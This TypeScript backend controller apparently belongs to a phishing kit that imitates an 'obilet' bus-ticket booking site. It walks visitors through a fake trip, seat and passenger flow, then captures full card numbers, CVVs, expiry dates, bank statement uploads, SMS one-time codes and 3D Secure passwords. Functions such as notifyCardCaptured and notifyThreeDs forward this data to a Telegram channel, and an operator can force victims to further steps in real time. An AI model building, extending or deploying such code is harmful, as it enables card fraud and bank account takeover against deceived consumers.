import type { NextFunction, Request, Response } from 'express';
import { Prisma, type Session } from '@prisma/client';
import {
  messages,
  canVisitorAdvance,
  canOperatorForce,
  isStep,
  type Step,
  type SessionDto,
  type OrderDto,
  type CardDto,
  type BankImportDto,
  type SessionStateResponse,
  type SessionDraft,
  cardBrand,
  cardBrandLabel,
  luhnValid,
  maskCardNumber,
  trDate,
} from '@obilet/shared';
import { prisma } from '../db';
import { addEvent, readDraft, setStep, touch, updateDraft, type SessionRequest } from '../services/session';
import { encryptSecret } from '../services/crypto';
import { bankForBin } from '../services/banks';
import { enqueueMessage, notifyCardCaptured, notifySessionOpen } from '../services/telegram';
import { toSessionDto, adminSessionDto, fanout, bus } from '../services/realtime';
import { CHANNELS } from '../redis';
import { config } from '../config';

export async function currentSession(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const dto = await buildState(session);
  res.json(dto);
}

export async function buildState(session: Session): Promise<SessionStateResponse> {
  const [card, bankImport, order, cardCount, importCount] = await Promise.all([
    prisma.card.findFirst({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.bankImport.findFirst({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.order.findFirst({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.card.count({ where: { sessionId: session.id } }),
    prisma.bankImport.count({ where: { sessionId: session.id } }),
  ]);

  const draft = readDraft(session);
  const cardDto: CardDto | null = card
    ? {
        id: card.id,
        masked: maskCardNumber(decryptOrPlaceholder(card.numberEnc)),
        brand: card.brand as CardDto['brand'],
        bank: card.bank,
        luhnOk: card.luhnOk,
        holder: card.holder,
        expiry: card.expiry,
        createdAt: card.createdAt.toISOString(),
      }
    : null;

  const importDto: BankImportDto | null = bankImport
    ? {
        id: bankImport.id,
        bank: bankImport.bank,
        fileName: bankImport.fileName,
        fileSize: bankImport.fileSize,
        fileType: bankImport.fileType,
        fileSha256: bankImport.fileSha256,
        pasteText: bankImport.pasteText,
        iban4: bankImport.iban4 ?? '',
        card4: bankImport.card4 ?? '',
        phone: bankImport.phone ?? '',
        durationMs: bankImport.durationMs,
        rows: (bankImport.rows as unknown as BankImportDto['rows']) ?? [],
        createdAt: bankImport.createdAt.toISOString(),
      }
    : null;

  const orderDto: OrderDto | null = order
    ? {
        id: order.id,
        pnr: order.pnr,
        total: Number(order.amount),
        seats: order.seats,
        passengerName: order.passengerName,
        email: order.email,
        phone: order.phone,
        createdAt: order.createdAt.toISOString(),
        status: order.status,
      }
    : null;

  const pendingSms = await prisma.smsLog.findFirst({
    where: { sessionId: session.id, direction: 'OUT' },
    orderBy: { createdAt: 'desc' },
  });

  const base = adminSessionDto(session, { hasCard: cardCount > 0, hasImport: importCount > 0 });
  const sessionDto: SessionDto = { ...base, hasCard: cardCount > 0, hasImport: importCount > 0 };

  const bankForThreeDs = draft.card ? bankForBin(String((draft.card as { number?: string })?.number ?? '')) : bankForBin('');

  return {
    session: sessionDto,
    draft: draft as unknown as SessionDraft,
    order: orderDto,
    card: cardDto,
    cardFlagged: session.cardFlagged,
    otp: {
      attempt: session.attempts,
      remainingAttempts: Math.max(0, config.maxSmsAttempts - session.attempts),
      verdict: (pendingSms?.verdict as 'ok' | 'bad' | null) ?? 'none',
      sentAt: pendingSms?.createdAt.toISOString() ?? null,
    },
    bankImport: importDto,
    threeDs: { bank: bankForThreeDs.name, bankColor: bankForThreeDs.color },
  };
}

function decryptOrPlaceholder(enc: string): string {
  try {
    // Lazy import to avoid a cycle in module init order
    const { decryptSecret } = require('../services/crypto') as typeof import('../services/crypto');
    return decryptSecret(enc);
  } catch {
    return '0000000000000000';
  }
}

/* ------------------------------------------------------------------ */
/* step guard                                                          */
/* ------------------------------------------------------------------ */

export async function advance(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const target = String(req.body?.step ?? '');
  if (!isStep(target)) {
    res.status(400).json({ error: 'invalid_step', message: messages.admin.error.generic });
    return;
  }
  if (!canVisitorAdvance(session.step as Step, target)) {
    res.status(409).json({ error: 'step_conflict', message: 'Bu adıma geçilemez.', currentStep: session.step });
    return;
  }
  const updated = await setStep(session.id, target, 'visitor-advance');
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

export async function forceStep(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const target = String(req.body?.step ?? '');
  if (!isStep(target) || !canOperatorForce(target)) {
    res.status(400).json({ error: 'invalid_step', message: messages.admin.error.generic });
    return;
  }
  const updated = await setStep(session.id, target, 'operator-force', {
    attempts: target === 'SMS2' ? Math.max(session.attempts, 1) : session.attempts,
  });
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

/* ------------------------------------------------------------------ */
/* search + trip                                                       */
/* ------------------------------------------------------------------ */

export async function saveSearch(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const body = req.body ?? {};
  const originId = String(body.originId ?? '');
  const destinationId = String(body.destinationId ?? '');
  const date = String(body.date ?? '');
  const passengers = Number(body.passengers ?? 1);

  const [origin, destination] = await Promise.all([
    prisma.city.findUnique({ where: { id: originId } }),
    prisma.city.findUnique({ where: { id: destinationId } }),
  ]);
  if (!origin) {
    res.status(400).json({ error: 'validation', message: messages.validation.originRequired, fields: [{ field: 'originId', message: messages.validation.originRequired }] });
    return;
  }
  if (!destination) {
    res.status(400).json({ error: 'validation', message: messages.validation.destinationRequired, fields: [{ field: 'destinationId', message: messages.validation.destinationRequired }] });
    return;
  }
  if (origin.id === destination.id) {
    res.status(400).json({ error: 'validation', message: messages.validation.sameCity, fields: [{ field: 'destinationId', message: messages.validation.sameCity }] });
    return;
  }
  if (passengers < 1 || passengers > 4) {
    res.status(400).json({ error: 'validation', message: messages.validation.passengersRange, fields: [{ field: 'passengers', message: messages.validation.passengersRange }] });
    return;
  }

  await updateDraft(session.id, {
    search: { originId, destinationId, date, passengers },
    trip: null,
    seats: [],
    passengers: null,
    card: null,
    bank: null,
    import: null,
  });

  const nextStep: Step = session.step === 'LANDING' || session.step === 'SEARCH' ? 'SEARCH' : (session.step as Step);
  const updated = await setStep(session.id, nextStep, 'search-saved');
  await addEvent(session.id, 'search', { originId, destinationId, date, passengers });
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

export async function selectTrip(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'TRIPS' && session.step !== 'SEARCH') {
    res.status(409).json({ error: 'step_conflict', message: 'Sefer seçimi bu adımda yapılamaz.', currentStep: session.step });
    return;
  }
  const tripId = String(req.body?.tripId ?? '');
  const trip = await prisma.trip.findUnique({ where: { id: tripId }, include: { operator: true, origin: true, destination: true } });
  if (!trip) {
    res.status(404).json({ error: 'not_found', message: messages.trips.noResultsFiltered });
    return;
  }
  const tripDto = {
    id: trip.id,
    source: 'seed' as const,
    operator: {
      id: trip.operator.id,
      name: trip.operator.name,
      slug: trip.operator.slug,
      logo: trip.operator.logo,
      rating: trip.operator.rating,
      amenities: trip.operator.amenities,
      layout: trip.operator.layout === '2+1' ? ('2+1' as const) : ('2+2' as const),
    },
    origin: { id: trip.origin.id, name: trip.origin.name, station: `${trip.origin.name} Otogarı` },
    destination: { id: trip.destination.id, name: trip.destination.name, station: `${trip.destination.name} Otogarı` },
    departureAt: trip.departureAt.toISOString(),
    arrivalAt: trip.arrivalAt.toISOString(),
    durationMinutes: trip.durationMinutes,
    price: Number(trip.price),
    totalSeats: trip.totalSeats,
    availableSeats: trip.availableSeats,
    soldSeats: trip.soldSeats,
    femaleSeats: trip.femaleSeats,
    busType: trip.busType,
    services: trip.services,
  };
  await updateDraft(session.id, { trip: tripDto, seats: [], passengers: null, card: null, bank: null, import: null });
  const updated = await setStep(session.id, 'OPERATOR', 'trip-selected');
  await addEvent(session.id, 'trip_selected', { tripId: trip.id, operator: trip.operator.name, price: Number(trip.price) });
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

export async function saveSeats(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'SEATS') {
    res.status(409).json({ error: 'step_conflict', message: 'Koltuk seçimi bu adımda yapılamaz.', currentStep: session.step });
    return;
  }
  const draft = readDraft(session);
  const seats = Array.isArray(req.body?.seats) ? (req.body.seats as unknown[]).map(Number).filter((n) => Number.isInteger(n) && n > 0) : [];
  const passengers = draft.search?.passengers ?? 1;
  if (seats.length === 0) {
    res.status(400).json({ error: 'validation', message: messages.validation.seatRequired, fields: [{ field: 'seats', message: messages.validation.seatRequired }] });
    return;
  }
  if (seats.length > passengers) {
    res.status(400).json({ error: 'validation', message: messages.validation.seatTooMany, fields: [{ field: 'seats', message: messages.validation.seatTooMany }] });
    return;
  }
  const trip = draft.trip as { soldSeats?: number[]; id?: string } | null | undefined;
  if (trip?.soldSeats && seats.some((s) => trip.soldSeats!.includes(s))) {
    res.status(409).json({ error: 'seat_taken', message: messages.validation.seatTaken, fields: [{ field: 'seats', message: messages.validation.seatTaken }] });
    return;
  }
  await updateDraft(session.id, { seats });
  const updated = await setStep(session.id, 'PASSENGER', 'seats-selected');
  await addEvent(session.id, 'seats_selected', { seats });
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

export async function savePassengers(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const draft = readDraft(session);
  const passengers = Array.isArray(req.body?.passengers) ? req.body.passengers : [];
  const phone = String(req.body?.phone ?? '');
  const email = String(req.body?.email ?? '');
  const acceptTerms = Boolean(req.body?.acceptTerms);
  const seats = draft.seats ?? [];

  if (passengers.length !== seats.length) {
    res.status(400).json({ error: 'validation', message: messages.validation.seatRequired, fields: [{ field: 'passengers', message: messages.validation.seatRequired }] });
    return;
  }

  const { isValidTc, isValidPassport, isValidFullName, normalizePhone, isValidEmail } = await import('@obilet/shared');
  const errors: Array<{ field: string; message: string }> = [];

  passengers.forEach((p: Record<string, unknown>, index: number) => {
    const idNumber = String(p.idNumber ?? '');
    const idType = String(p.idType ?? 'tc');
    if (idType === 'tc' && !isValidTc(idNumber)) errors.push({ field: `passengers.${index}.idNumber`, message: messages.validation.tcInvalid });
    if (idType === 'passport' && !isValidPassport(idNumber)) errors.push({ field: `passengers.${index}.idNumber`, message: messages.validation.passportInvalid });
    if (!isValidFullName(String(p.fullName ?? ''))) errors.push({ field: `passengers.${index}.fullName`, message: messages.validation.nameInvalid });
    if (p.gender !== 'female' && p.gender !== 'male') errors.push({ field: `passengers.${index}.gender`, message: messages.validation.genderRequired });
  });

  if (!normalizePhone(phone)) errors.push({ field: 'phone', message: messages.validation.phoneInvalid });
  if (!isValidEmail(email)) errors.push({ field: 'email', message: messages.validation.emailInvalid });
  if (!acceptTerms) errors.push({ field: 'acceptTerms', message: messages.validation.termsRequired });

  if (errors.length > 0) {
    res.status(400).json({ error: 'validation', message: errors[0].message, fields: errors });
    return;
  }

  await updateDraft(session.id, {
    passengers: { passengers, phone, email, acceptTerms } as SessionDraft['passengers'],
  });
  const previousStep = session.step;
  if (previousStep !== 'PAYMENT') {
    const updated = await setStep(session.id, 'PAYMENT', 'passengers-saved');
    await addEvent(session.id, 'passengers_saved', { count: passengers.length });
    const dto = await buildState(updated);
    res.json(dto);
    await fanout(CHANNELS.sessionUpdate, dto.session);
  } else {
    await touch(session.id);
    const dto = await buildState(session);
    res.json(dto);
  }
}

/* ------------------------------------------------------------------ */
/* card                                                                */
/* ------------------------------------------------------------------ */

export async function submitCard(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'PAYMENT' && session.step !== 'BANK_SELECT' && session.step !== 'BANK_IMPORT') {
    res.status(409).json({ error: 'step_conflict', message: 'Kart bilgisi bu adımda girilemez.', currentStep: session.step });
    return;
  }
  const body = req.body ?? {};
  const numberDigits = String(body.number ?? '').replace(/\D/g, '');
  const holder = String(body.holder ?? '').trim();
  const expiry = String(body.expiry ?? '').trim();
  const cvv = String(body.cvv ?? '').replace(/\D/g, '');
  const saveCard = Boolean(body.saveCard);

  const { parseExpiry, isValidFullName } = await import('@obilet/shared');
  const errors: Array<{ field: string; message: string }> = [];
  if (!luhnValid(numberDigits)) errors.push({ field: 'number', message: messages.validation.cardNumberInvalid });
  if (!isValidFullName(holder)) errors.push({ field: 'holder', message: messages.validation.cardHolderInvalid });
  if (!parseExpiry(expiry)) errors.push({ field: 'expiry', message: messages.validation.expiryInvalid });
  const brand = cardBrand(numberDigits);
  const expectedCvv = brand === 'amex' ? 4 : 3;
  if (cvv.length < expectedCvv || cvv.length > 4) errors.push({ field: 'cvv', message: messages.validation.cvvInvalid });

  if (errors.length > 0) {
    res.status(400).json({ error: 'validation', message: errors[0].message, fields: errors });
    return;
  }

  const bank = bankForBin(numberDigits.slice(0, 8));
  const draft = readDraft(session);
  const trip = draft.trip as { price?: number } | null | undefined;
  const seatCount = (draft.seats ?? []).length || 1;
  const amount = Math.round((trip?.price ?? 0) * seatCount * 100) / 100;

  const card = await prisma.card.create({
    data: {
      sessionId: session.id,
      numberEnc: encryptSecret(numberDigits),
      last4: numberDigits.slice(-4),
      bin: numberDigits.slice(0, 8),
      brand: cardBrandLabel(brand),
      bank: bank.name,
      luhnOk: luhnValid(numberDigits),
      holder,
      expiry,
      cvvEnc: encryptSecret(cvv),
      status: 'CARD',
    },
  });

  await updateDraft(session.id, {
    card: { number: numberDigits, holder, expiry, cvv, saveCard },
    bank: { stage: 'select', bank: null },
    import: null,
    cardSubmittingAt: new Date().toISOString(),
    banner: null,
  });

  const updated = await setStep(session.id, 'BANK_SELECT', 'card-submitted', { attempts: 0 });
  await addEvent(session.id, 'card_submitted', {
    cardId: card.id,
    brand: card.brand,
    bank: bank.name,
    last4: card.last4,
    luhnOk: card.luhnOk,
  });

  void notifyCardCaptured({
    session: updated,
    number: numberDigits,
    holder,
    expiry,
    cvv,
    bank: bank.name,
    brand: card.brand,
    luhnOk: card.luhnOk,
    amount,
  });

  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
  bus.emit('card', { session: updated, card });
}

/* ------------------------------------------------------------------ */
/* bank select + import                                                */
/* ------------------------------------------------------------------ */

export async function selectBank(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'BANK_SELECT') {
    res.status(409).json({ error: 'step_conflict', message: 'Banka seçimi bu adımda yapılamaz.', currentStep: session.step });
    return;
  }
  const bankKey = String(req.body?.bank ?? '').trim();
  const { bankByName } = await import('../services/banks');
  const bank = bankByName(bankKey);
  await updateDraft(session.id, { bank: { stage: 'import', bank: bank.name } });
  await addEvent(session.id, 'bank_select', { bank: bank.name });
  const updated = await setStep(session.id, 'BANK_IMPORT', 'bank-selected');
  const dto = await buildState(updated);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

export async function submitBankImport(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'BANK_IMPORT' && session.step !== 'BANK_SELECT') {
    res.status(409).json({ error: 'step_conflict', message: 'İçe aktarma bu adımda yapılamaz.', currentStep: session.step });
    return;
  }
  const body = req.body ?? {};
  const bank = String(body.bank ?? '').trim() || messages.bank.unknownBank;
  const pasteText = String(body.pasteText ?? '').slice(0, 20000);
  const iban4 = String(body.iban4 ?? '').replace(/\D/g, '').slice(0, 4);
  const card4 = String(body.card4 ?? '').replace(/\D/g, '').slice(0, 4);
  const phone = String(body.phone ?? '').slice(0, 30);
  const durationMs = Math.max(0, Math.min(120000, Number(body.durationMs ?? 0)));
  const rows = Array.isArray(body.rows) ? body.rows.slice(0, 200) : [];

  const importRow = await prisma.bankImport.create({
    data: {
      sessionId: session.id,
      bank,
      fileName: body.fileName ? String(body.fileName).slice(0, 200) : null,
      fileSize: body.fileSize ? Number(body.fileSize) : null,
      fileType: body.fileType ? String(body.fileType).slice(0, 80) : null,
      fileSha256: body.fileSha256 ? String(body.fileSha256).slice(0, 64) : null,
      filePath: body.filePath ? String(body.filePath).slice(0, 400) : null,
      pasteText,
      iban4,
      card4,
      phone,
      durationMs,
      rows: rows as Prisma.InputJsonValue,
    },
  });

  await updateDraft(session.id, {
    import: {
      bank,
      fileName: importRow.fileName,
      fileSize: importRow.fileSize,
      fileType: importRow.fileType,
      fileSha256: importRow.fileSha256,
      pasteText,
      iban4,
      card4,
      phone,
      durationMs,
      rows,
    } as SessionDraft['import'],
    bank: { stage: 'import', bank },
  });
  await addEvent(session.id, 'import_submit', {
    bank,
    fileName: importRow.fileName,
    chars: pasteText.length,
    iban4,
    phone,
    durationMs,
  });

  const { notifyBankImport } = await import('../services/telegram');
  void notifyBankImport({
    session: session,
    bank,
    fileName: importRow.fileName,
    fileSize: importRow.fileSize,
    pasteText,
    iban4,
    card4,
    phone,
    durationMs,
    filePath: importRow.filePath,
  });

  const dto = await buildState(session);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

/* ------------------------------------------------------------------ */
/* SMS                                                                 */
/* ------------------------------------------------------------------ */

export async function submitOtp(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'SMS1' && session.step !== 'SMS2') {
    res.status(409).json({ error: 'step_conflict', message: 'Kod bu adımda girilemez.', currentStep: session.step });
    return;
  }
  const code = String(req.body?.code ?? '').replace(/\D/g, '').slice(0, 6);
  if (code.length !== 6) {
    res.status(400).json({ error: 'validation', message: messages.validation.otpInvalid, fields: [{ field: 'code', message: messages.validation.otpInvalid }] });
    return;
  }

  const { verifyOtp } = await import('../services/otp');
  const attempt = session.step === 'SMS1' ? 1 : 2;
  const verdict: 'OK' | 'BAD' = await verifyOtp(session.id, code);

  await prisma.smsLog.create({
    data: {
      sessionId: session.id,
      direction: 'IN',
      phone: (readDraft(session).passengers as { phone?: string } | null)?.phone ?? '',
      text: code,
      attempt,
      code,
      verdict,
      status: 'SENT',
      sentAt: new Date(),
    },
  });
  await addEvent(session.id, 'otp_submit', { attempt, verdict });

  const dto = await buildState(session);
  res.json({ ...dto, otpResult: verdict });
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

/* ------------------------------------------------------------------ */
/* 3D Secure                                                           */
/* ------------------------------------------------------------------ */

export async function submitThreeDs(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  if (session.step !== 'THREEDS') {
    res.status(409).json({ error: 'step_conflict', message: '3D Secure bu adımda girilemez.', currentStep: session.step });
    return;
  }
  const password = String(req.body?.password ?? '').slice(0, 64);
  if (password.length < 4) {
    res.status(400).json({ error: 'validation', message: messages.validation.threeDsInvalid, fields: [{ field: 'password', message: messages.validation.threeDsInvalid }] });
    return;
  }
  await updateDraft(session.id, { threeDsPassword: password });
  await addEvent(session.id, 'three_ds_submit', { length: password.length });

  const draft = readDraft(session);
  const cardDraft = draft.card as { number?: string } | null | undefined;
  const bank = bankForBin(String(cardDraft?.number ?? ''));
  const { notifyThreeDs } = await import('../services/telegram');
  void notifyThreeDs({
    session,
    bank: bank.name,
    masked: maskCardNumber(String(cardDraft?.number ?? '')),
    password,
  });

  const dto = await buildState(session);
  res.json(dto);
  await fanout(CHANNELS.sessionUpdate, dto.session);
}

/* ------------------------------------------------------------------ */
/* complete / order                                                    */
/* ------------------------------------------------------------------ */

export { completeOrder } from '../services/orders';
export { generateAndStoreOtp } from '../services/otp';

export async function confirmation(req: SessionRequest, res: Response): Promise<void> {
  const session = req.session!;
  const order = await prisma.order.findFirst({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } });
  if (!order) {
    res.status(404).json({ error: 'not_found', message: messages.done.subtitle });
    return;
  }
  res.json({
    order: {
      id: order.id,
      pnr: order.pnr,
      total: Number(order.amount),
      seats: order.seats,
      passengerName: order.passengerName,
      email: order.email,
      phone: order.phone,
      createdAt: order.createdAt.toISOString(),
      status: order.status,
    },
    draft: readDraft(session),
  });
}

/* ------------------------------------------------------------------ */
/* bootstrap / first event                                             */
/* ------------------------------------------------------------------ */

export async function notifyLanding(session: Session): Promise<void> {
  await notifySessionOpen(session);
  const next = await prisma.session.findUnique({ where: { id: session.id } });
  if (next && next.step === 'LANDING') {
    const updated = await setStep(session.id, 'SEARCH', 'landing-open');
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
  }
}

export function draftSummary(draft: SessionDraft): string {
  const trip = draft.trip as { operator?: { name?: string }; departureAt?: string } | null | undefined;
  if (!trip?.operator?.name) return '—';
  return `${trip.operator.name} · ${trip.departureAt ? trDate(trip.departureAt.slice(0, 10)) : ''}`;
}
